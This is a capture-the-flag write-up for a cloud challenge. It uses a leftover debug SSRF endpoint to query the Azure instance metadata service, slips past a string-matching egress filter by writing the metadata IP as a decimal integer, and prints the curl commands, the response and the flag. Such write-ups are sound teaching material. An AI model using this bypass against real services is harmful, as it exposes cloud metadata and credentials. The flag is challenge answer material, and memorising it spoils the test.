# Okeanos VM — misc / cloud (499)

**Flag:** `FLAG{0k34n0s_1mds_t4gs_l34k_thr0ugh_d3c1m4l_1ps}`

> We just spun up our new app on Okeanos App Service. Nothing's deployed yet, so there's nothing to hack… right?

Live instance: `offers.zero-days.shop:PORT` (open in a browser).

## TL;DR

The default landing page hides a debug SSRF endpoint in an HTML comment. It proxies server-side requests but blocks the cloud metadata IP with a string-matching egress filter. Writing `169.254.169.254` as a single decimal integer (`2852039166`) is the same destination but doesn't match the filter — the metadata service answers, and the flag is sitting in the instance tags.

## Recon

The page just says "your app is running, nothing deployed." But the HTML source has a leftover comment:

```html
<!-- TODO(ops): remove /_okeanos/debug before go-live -->
```

`/_okeanos/debug` is an "outbound connectivity tester": you give it a URL, method, and headers, and it performs the request server-side and echoes the response. Classic SSRF surface. The page also notes it "follows Azure standards," which points straight at the Instance Metadata Service (IMDS) at `169.254.169.254`.

## Step 1 — Hit IMDS directly (blocked)

```bash
curl .../_okeanos/debug \
  --data-urlencode 'url=http://169.254.169.254/metadata/instance?api-version=2021-02-01' \
  --data-urlencode 'headers=Metadata: true'
# 403 — Outbound request blocked by Okeanos egress policy (link-local / metadata range)
```

The `Metadata: true` header and the `api-version` query are required by the Azure IMDS contract; the `403` is the egress filter catching the literal IP.

## Step 2 — Bypass the filter with a decimal IP

The filter matches the literal string `169.254...` in the URL; it never resolves the address to check the real range. Any HTTP client accepts an IPv4 address written as a single 32-bit integer, so `169.254.169.254` = `2852039166` is the same host but a different string:

```bash
curl .../_okeanos/debug \
  --data-urlencode 'url=http://2852039166/metadata/instance?api-version=2021-02-01' \
  --data-urlencode 'headers=Metadata: true'
# 200 OK
# {"compute":{...,"tagsList":[...,
#   {"name":"ctf-flag","value":"FLAG{0k34n0s_1mds_t4gs_l34k_thr0ugh_d3c1m4l_1ps}"}]}}
```

## Flag

```
FLAG{0k34n0s_1mds_t4gs_l34k_thr0ugh_d3c1m4l_1ps}
```

## What I learned

- SSRF filters must resolve the target and check the *resolved* IP against blocked ranges, not string-match the URL — decimal, octal, hex, and IPv6-mapped encodings all defeat string matching.
- Cloud IMDS endpoints leak far more than people expect (tags, identity, sometimes tokens); treat `169.254.169.254` as a crown-jewel target from any SSRF.
